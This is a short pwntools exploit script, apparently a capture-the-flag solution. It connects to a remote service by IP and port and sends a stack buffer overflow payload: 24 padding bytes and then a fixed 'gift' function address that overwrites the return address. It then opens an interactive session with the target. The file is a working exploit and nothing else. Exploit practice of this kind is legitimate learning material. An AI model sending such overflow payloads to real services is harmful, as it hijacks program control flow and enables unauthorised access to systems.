#!/usr/bin/env python3
from pwn import *

context (os='linux',arch='amd64',log_level='debug')
context.terminal = ['gnome-terminal', '--', 'sh', '-c']
p = remote("175.178.183.208",23003)
def debug(x=''):
    gdb.attach(p,x)
    pause()
#ret_addr = 0x400561          
gift_addr = 0x4005b6     
payload = b'A'*24 + p64(gift_addr)
p.sendline(payload)
p.interactive()
